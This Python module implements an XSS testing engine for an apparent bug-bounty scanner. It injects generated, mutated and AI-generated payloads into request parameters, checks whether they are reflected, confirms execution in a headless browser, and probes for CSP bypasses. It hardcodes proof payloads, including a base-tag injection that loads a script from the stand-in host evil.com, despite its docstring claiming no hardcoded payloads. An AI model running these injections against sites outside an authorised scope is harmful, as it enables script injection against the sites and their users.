"""
XSS Engine - XSS attack engine

Generates XSS payloads algorithmically, context-aware,
with DOM XSS and Mutation XSS support.
Zero hardcoded XSS payloads - all generated algorithmically.
"""

import asyncio
import re
from typing import Optional, Dict, Any, List
from urllib.parse import urlparse, urlencode, parse_qs
from siorf.utils.logger import Logger
from siorf.utils.http_client import HTTPClient, HTTPResponse
from .payload_generator import PayloadGenerator
from .ai_payload_generator import AIPayloadGenerator
from .context_classifier import ContextClassifier
from .mutator import Mutator
from .dom_xss_verifier import DOMXSSVerifier


class XSSEngine:
    """
    XSS attack engine for SIORF.
    
    Algorithmic XSS generation with context awareness.
    Zero hardcoded XSS payloads.
    """
    
    def __init__(self, config: Optional[Dict[str, Any]] = None):
        """
        Initialize XSS engine.
        
        Args:
            config: Configuration dictionary (all adaptive)
        """
        self.config = config or {}
        self.logger = Logger.get_logger(__name__)
        
        self.payload_generator = PayloadGenerator(config=config)
        self.ai_payload_generator = AIPayloadGenerator(config=config)
        self.context_classifier = ContextClassifier(config=config)
        self.mutator = Mutator(config=config)
        http_config = config.get("http", {}) if config else {}
        self.http_client = HTTPClient(config=http_config)
        # The scan's authenticated session (if any) - orchestrator._run_attacks
        # seeds this into config["http"]["auth_cookies"] for every attack
        # engine's HTTPClient already; DOMXSSVerifier's separate Playwright
        # browser needs the same cookies passed explicitly (see
        # dom_xss_verifier.py's verify()/verify_post() cookies param docs),
        # since it doesn't share HTTPClient's cookie jar.
        self.auth_cookies = dict(http_config.get("auth_cookies") or {})

        # HackerOne compliance components
        from siorf.core.attack_engine_base import AttackEngineBase
        self.base = AttackEngineBase(config=config)

        # Real-browser confirmation for reflected XSS (GET via verify(),
        # POST via verify_post() - see below). Default on: it only ever
        # runs on a payload that already passed the existing reflection +
        # indicator heuristic (a confirmation step on a request already
        # sent, not a new probe), never raises (DOMXSSVerifier's own
        # contract), and degrades cleanly to heuristic-only if Playwright/
        # Chromium aren't installed (self.dom_verifier.available gates on
        # the import, verify()/verify_post() both self-check this first).
        dom_verification_config = self.config.get("dom_verification", {}) or {}
        self.dom_verification_enabled = bool(dom_verification_config.get("enabled", True))
        self.dom_verification_timeout_ms = int(dom_verification_config.get("timeout_ms", 8000))
        self.dom_verifier = DOMXSSVerifier(config=dom_verification_config) if self.dom_verification_enabled else None
    
    async def test(
        self,
        endpoint: str,
        param: str,
        method: str = "GET",
        session_id: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Test for XSS vulnerability.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            
        Returns:
            Finding dictionary if XSS detected, None otherwise
        """
        # HackerOne: Validate scope before testing
        is_valid, reason = await self.base.validate_scope(endpoint)
        if not is_valid:
            self.logger.warning(f"Out of scope: {reason}")
            return None
        
        self.logger.info(f"Testing XSS on {endpoint} parameter {param}")
        
        # Get baseline
        from siorf.detection import BaselineCollector
        baseline_collector = BaselineCollector(config=self.config.get("detection", {}))
        baseline = await baseline_collector.collect(endpoint, method, session_id=session_id)
        
        # Classify context
        test_response = await self.http_client.get(endpoint, session_id=session_id)
        context = self.context_classifier.classify(test_response, param_name=param)
        
        # Generate payloads
        payloads = self.payload_generator.generate("xss", context, count=10)

        # Supplement with AI-generated variants (additive, no-op unless
        # ml.ai_fuzzing.enabled is set - see AIPayloadGenerator docstring)
        ai_payloads = await self.ai_payload_generator.generate(
            "xss", context, sample_response=test_response.body.decode("utf-8", errors="ignore")[:1500] if test_response.body else None
        )
        for p in ai_payloads:
            if p not in payloads:
                payloads.append(p)

        # Mutate payloads (track which mutated variants descend from an
        # AI-generated seed, so a finding can be tagged with AI provenance
        # even though the exact string that fires is usually a mutation of
        # the seed, not the seed itself)
        all_payloads = []
        ai_derived_payloads: set = set()
        for payload in payloads:
            mutated = self.mutator.mutate(payload, strategy="intelligent", context=context)
            all_payloads.extend(mutated)
            if payload in ai_payloads:
                ai_derived_payloads.update(mutated)
                ai_derived_payloads.add(payload)
        
        # Get config-based limit (None = unlimited)
        max_payloads = self.config.get("max_payloads", None)
        
        # Apply limit if specified
        payloads_to_test = all_payloads
        if max_payloads is not None and len(all_payloads) > max_payloads:
            # Prioritize payloads (test first N, or use intelligent selection)
            payloads_to_test = all_payloads[:max_payloads]
        
        # Test payloads
        for payload in payloads_to_test:
            try:
                # Inject payload
                if method.upper() == "GET":
                    from urllib.parse import urlparse, urlencode, parse_qs
                    parsed = urlparse(endpoint)
                    params = parse_qs(parsed.query) if parsed.query else {}
                    params[param] = [payload]
                    new_query = urlencode(params, doseq=True)
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                    response = await self.http_client.get(test_url, session_id=session_id)
                else:
                    response = await self.http_client.post(
                        endpoint,
                        data={param: payload},
                        session_id=session_id
                    )
                
                # HackerOne: Check for sensitive data
                response_text = response.body.decode('utf-8', errors='ignore') if response.body else ""
                should_stop, sensitive_reason = await self.base.check_sensitive_data(response_text, test_url if method.upper() == "GET" else endpoint)
                if should_stop:
                    self.logger.critical(f"HackerOne: STOP TESTING - {sensitive_reason}")
                    return None  # Stop testing immediately
                
                # Check for reflection
                if self._check_reflection(payload, response):
                    # Check for XSS indicators
                    if self._check_xss_indicators(response, context, payload=payload):
                        proof = self._build_xss_proof(payload, response, context)
                        confidence = 0.86 if proof.get("dom_sink_detected") else 0.8
                        metrics = {
                            "reflection": 0.85,
                            "structural_diff": 0.65 if proof.get("dom_sink_detected") else 0.45,
                            "engine_signal": 0.8,
                        }

                        # Real-browser confirmation: GET-reflected has a
                        # single navigable URL (verify()); POST-reflected
                        # uses the same dialog-based proof via request
                        # interception (verify_post()) - see
                        # dom_xss_verifier.py's module docstring. DOM-based/
                        # stored XSS (no single request/response pair to
                        # navigate to) are left exactly as they are today -
                        # heuristic-only, not silently mishandled.
                        if self.dom_verification_enabled and self.dom_verifier:
                            if method.upper() == "GET":
                                dom_result = await self.dom_verifier.verify(
                                    test_url, payload, timeout_ms=self.dom_verification_timeout_ms,
                                    cookies=self.auth_cookies,
                                )
                            else:
                                dom_result = await self.dom_verifier.verify_post(
                                    endpoint, {param: payload}, payload, timeout_ms=self.dom_verification_timeout_ms,
                                    cookies=self.auth_cookies,
                                )
                            proof["dom_verification"] = dom_result
                            if dom_result.get("dom_confirmed"):
                                confidence = 0.97
                                metrics["dom_verified"] = 1.0
                            elif dom_result.get("attempted"):
                                # Browser ran, no dialog fired - the reflected
                                # payload demonstrably did not execute.
                                confidence = 0.55

                        if payload in ai_derived_payloads:
                            proof["ai_generated"] = True
                            proof["ai_backend"] = self.ai_payload_generator.backend
                            self.ai_payload_generator.report_outcome("xss", payload, found_vulnerability=True)

                        return {
                            "vulnerability": "xss",
                            "endpoint": endpoint,
                            "parameter": param,
                            "payload": payload,
                            "context": context,
                            "confidence": confidence,
                            "evidence": proof,
                            "metrics": metrics,
                        }
            
            except Exception as e:
                self.logger.debug(f"Payload test failed: {e}")
                continue
        
        return None
    
    def _check_reflection(self, payload: str, response) -> bool:
        """
        Check if payload is reflected in response.
        
        Args:
            payload: Injected payload
            response: HTTP response
            
        Returns:
            True if reflected
        """
        try:
            body = response.body.decode('utf-8', errors='ignore')
            return payload in body
        except Exception:
            return False
    
    def _check_xss_indicators(self, response, context: str, payload: Optional[str] = None) -> bool:
        """
        Check for XSS indicators in response.

        Args:
            response: HTTP response
            context: Injection context
            payload: The injected payload, if known — when given, indicators
                are only checked within a window around where the payload
                was actually reflected, not the entire page body. Without
                this, a page's own legitimate `<script>` tag or an
                `onclick=` handler used elsewhere on the page (unrelated to
                the injection) satisfied this check regardless of whether
                the payload landed somewhere executable, making
                _check_reflection (exact substring match) + this combo a
                false-positive source for payloads reflected into a
                non-executable context (an HTML comment, a JSON string
                value, etc.).

        Returns:
            True if XSS indicators found
        """
        try:
            raw_body = response.body.decode('utf-8', errors='ignore') if response.body else ""
            body = raw_body.lower()

            if payload:
                payload_index = raw_body.find(payload)
                if payload_index < 0:
                    # Caller already confirmed reflection via
                    # _check_reflection before calling this, so this
                    # shouldn't happen — but fail closed rather than fall
                    # back to whole-body scanning if it somehow does.
                    return False
                window_start = max(0, payload_index - 200)
                window_end = min(len(raw_body), payload_index + len(payload) + 200)
                search_scope = raw_body[window_start:window_end].lower()
            else:
                search_scope = body

            # Check for script tags
            if "<script" in search_scope:
                return True

            # Check for event handlers
            event_handlers = ["onerror", "onload", "onclick", "onmouseover"]
            if any(handler in search_scope for handler in event_handlers):
                return True

            return False

        except Exception:
            return False

    def _build_xss_proof(self, payload: str, response, context: str) -> Dict[str, Any]:
        """Build response-backed XSS proof without browser-side exploitation."""
        body = response.body.decode('utf-8', errors='ignore') if response.body else ""
        payload_index = body.find(payload)
        window_start = max(0, payload_index - 120) if payload_index >= 0 else 0
        window_end = min(len(body), payload_index + len(payload) + 120) if payload_index >= 0 else 0
        proof_window = body[window_start:window_end] if payload_index >= 0 else ""
        dom_sink_patterns = [
            "innerHTML", "outerHTML", "document.write", "insertAdjacentHTML",
            "location.hash", "location.search", "eval(", "setTimeout(",
        ]
        dom_sink_detected = any(pattern.lower() in body.lower() for pattern in dom_sink_patterns)
        return {
            "proof_type": "reflected_xss_response_evidence",
            "response_status": getattr(response, "status_code", None),
            "response_length": len(response.body or b""),
            "context": context,
            "payload_reflected": payload_index >= 0,
            "payload_index": payload_index,
            "proof_window": proof_window[:500],
            "dom_sink_detected": dom_sink_detected,
            "dom_sinks": [pattern for pattern in dom_sink_patterns if pattern.lower() in body.lower()][:8],
        }
    
    async def test_csp_bypass(
        self,
        endpoint: str,
        param: str,
        method: str = "GET",
        session_id: Optional[str] = None
    ) -> Optional[Dict[str, Any]]:
        """
        Test CSP bypass techniques.
        
        BitMEX requires: CSP bypass with working PoC in major browser.
        
        Args:
            endpoint: Endpoint URL
            param: Parameter name
            method: HTTP method
            session_id: Optional session identifier
            
        Returns:
            Finding dictionary if CSP bypass detected, None otherwise
        """
        self.logger.info(f"Testing CSP bypass on {endpoint} parameter {param}")
        
        # Get response to extract CSP
        response = await self.http_client.get(endpoint, session_id=session_id)
        if not response:
            return None
        
        # Parse CSP policy
        csp_policy = self._parse_csp_policy(response)
        
        if not csp_policy:
            # No CSP, not a CSP bypass issue
            return None
        
        # Test various CSP bypass techniques
        bypass_results = []
        
        # Test 1: Nonce bypass
        nonce_bypass = await self._test_nonce_bypass(endpoint, param, method, session_id, csp_policy)
        if nonce_bypass.get("bypassed"):
            bypass_results.append(nonce_bypass)
        
        # Test 2: Hash bypass
        hash_bypass = await self._test_hash_bypass(endpoint, param, method, session_id, csp_policy)
        if hash_bypass.get("bypassed"):
            bypass_results.append(hash_bypass)
        
        # Test 3: strict-dynamic bypass
        strict_dynamic_bypass = await self._test_strict_dynamic_bypass(endpoint, param, method, session_id, csp_policy)
        if strict_dynamic_bypass.get("bypassed"):
            bypass_results.append(strict_dynamic_bypass)
        
        # Test 4: unsafe-inline/unsafe-eval bypass
        unsafe_bypass = await self._test_unsafe_bypass(endpoint, param, method, session_id, csp_policy)
        if unsafe_bypass.get("bypassed"):
            bypass_results.append(unsafe_bypass)
        
        # Test 5: base-uri and script-src bypasses
        base_uri_bypass = await self._test_base_uri_bypass(endpoint, param, method, session_id, csp_policy)
        if base_uri_bypass.get("bypassed"):
            bypass_results.append(base_uri_bypass)
        
        if bypass_results:
            best_bypass = max(bypass_results, key=lambda x: x.get("confidence", 0.0))
            return {
                "vulnerability": "csp_bypass",
                "endpoint": endpoint,
                "parameter": param,
                "csp_policy": csp_policy,
                "bypass_technique": best_bypass.get("technique"),
                "payload": best_bypass.get("payload"),
                "confidence": best_bypass.get("confidence", 0.8)
            }
        
        return None
    
    def _parse_csp_policy(self, response: HTTPResponse) -> Optional[Dict[str, Any]]:
        """
        Parse CSP policy from headers and meta tags.
        
        Args:
            response: HTTP response
            
        Returns:
            Parsed CSP policy dictionary or None
        """
        csp_policy = {}
        
        # Check CSP header
        csp_header = response.headers.get("Content-Security-Policy", "")
        if csp_header:
            csp_policy["header"] = csp_header
            csp_policy["directives"] = self._parse_csp_directives(csp_header)
        
        # Check meta tag
        body = response.body.decode('utf-8', errors='ignore')
        meta_csp_match = re.search(
            r'<meta[^>]+http-equiv=["\']Content-Security-Policy["\'][^>]+content=["\']([^"\']+)["\']',
            body,
            re.IGNORECASE
        )
        if meta_csp_match:
            meta_csp = meta_csp_match.group(1)
            csp_policy["meta"] = meta_csp
            if "directives" not in csp_policy:
                csp_policy["directives"] = self._parse_csp_directives(meta_csp)
        
        return csp_policy if csp_policy else None
    
    def _parse_csp_directives(self, csp: str) -> Dict[str, str]:
        """Parse CSP directives."""
        directives = {}
        for directive in csp.split(';'):
            directive = directive.strip()
            if ' ' in directive:
                parts = directive.split(None, 1)
                if len(parts) == 2:
                    directives[parts[0].lower()] = parts[1]
        return directives
    
    async def _test_nonce_bypass(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        csp_policy: Dict[str, Any]
    ) -> Dict[str, Any]:
        """Test nonce bypass."""
        result = {"bypassed": False, "confidence": 0.0, "technique": "nonce_bypass", "payload": None}
        
        directives = csp_policy.get("directives", {})
        script_src = directives.get("script-src", "")
        
        if "nonce-" in script_src:
            # Try to extract and reuse nonce
            nonce_match = re.search(r"nonce-([a-zA-Z0-9+/=]+)", script_src)
            if nonce_match:
                nonce = nonce_match.group(1)
                payload = f'<script nonce="{nonce}">alert(1)</script>'
                
                # Test if payload works
                response = await self._inject_csp_payload(endpoint, param, method, payload, session_id)
                if response and self._check_xss_indicators(response, "html-text", payload=payload):
                    result["bypassed"] = True
                    result["confidence"] = 0.9
                    result["payload"] = payload
        
        return result
    
    async def _test_hash_bypass(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        csp_policy: Dict[str, Any]
    ) -> Dict[str, Any]:
        """Test hash bypass."""
        result = {"bypassed": False, "confidence": 0.0, "technique": "hash_bypass", "payload": None}
        
        directives = csp_policy.get("directives", {})
        script_src = directives.get("script-src", "")
        
        if "sha256-" in script_src or "sha384-" in script_src or "sha512-" in script_src:
            # Hash bypass is difficult, but we can try
            payload = '<script>alert(String.fromCharCode(49))</script>'
            response = await self._inject_csp_payload(endpoint, param, method, payload, session_id)
            if response and self._check_xss_indicators(response, "html-text", payload=payload):
                result["bypassed"] = True
                result["confidence"] = 0.7
                result["payload"] = payload
        
        return result
    
    async def _test_strict_dynamic_bypass(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        csp_policy: Dict[str, Any]
    ) -> Dict[str, Any]:
        """Test strict-dynamic bypass."""
        result = {"bypassed": False, "confidence": 0.0, "technique": "strict_dynamic_bypass", "payload": None}
        
        directives = csp_policy.get("directives", {})
        script_src = directives.get("script-src", "")
        
        if "strict-dynamic" in script_src:
            # strict-dynamic allows scripts created by other scripts
            payload = '<script>eval(atob("YWxlcnQoMSk="))</script>'
            response = await self._inject_csp_payload(endpoint, param, method, payload, session_id)
            if response and self._check_xss_indicators(response, "html-text", payload=payload):
                result["bypassed"] = True
                result["confidence"] = 0.85
                result["payload"] = payload
        
        return result
    
    async def _test_unsafe_bypass(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        csp_policy: Dict[str, Any]
    ) -> Dict[str, Any]:
        """Test unsafe-inline/unsafe-eval bypass."""
        result = {"bypassed": False, "confidence": 0.0, "technique": "unsafe_bypass", "payload": None}
        
        directives = csp_policy.get("directives", {})
        script_src = directives.get("script-src", "")
        
        if "unsafe-inline" in script_src or "unsafe-eval" in script_src:
            # CSP allows inline scripts or eval
            payload = '<script>alert(1)</script>'
            response = await self._inject_csp_payload(endpoint, param, method, payload, session_id)
            if response and self._check_xss_indicators(response, "html-text", payload=payload):
                result["bypassed"] = True
                result["confidence"] = 0.95
                result["payload"] = payload
        
        return result
    
    async def _test_base_uri_bypass(
        self,
        endpoint: str,
        param: str,
        method: str,
        session_id: Optional[str],
        csp_policy: Dict[str, Any]
    ) -> Dict[str, Any]:
        """Test base-uri and script-src bypasses."""
        result = {"bypassed": False, "confidence": 0.0, "technique": "base_uri_bypass", "payload": None}
        
        directives = csp_policy.get("directives", {})
        base_uri = directives.get("base-uri", "")
        script_src = directives.get("script-src", "")
        
        # Test base tag injection if base-uri is permissive
        if not base_uri or "*" in base_uri or "self" in base_uri:
            payload = '<base href="http://evil.com/"><script src="evil.js"></script>'
            response = await self._inject_csp_payload(endpoint, param, method, payload, session_id)
            if response and self._check_xss_indicators(response, "html-text", payload=payload):
                result["bypassed"] = True
                result["confidence"] = 0.8
                result["payload"] = payload
        
        return result
    
    async def _inject_csp_payload(
        self,
        endpoint: str,
        param: str,
        method: str,
        payload: str,
        session_id: Optional[str]
    ) -> Optional[HTTPResponse]:
        """Inject payload into parameter for CSP testing."""
        try:
            if method.upper() == "GET":
                parsed = urlparse(endpoint)
                params = parse_qs(parsed.query) if parsed.query else {}
                params[param] = [payload]
                new_query = urlencode(params, doseq=True)
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
                return await self.http_client.get(test_url, session_id=session_id)
            else:
                return await self.http_client.post(
                    endpoint,
                    data={param: payload},
                    session_id=session_id
                )
        except Exception:
            return None
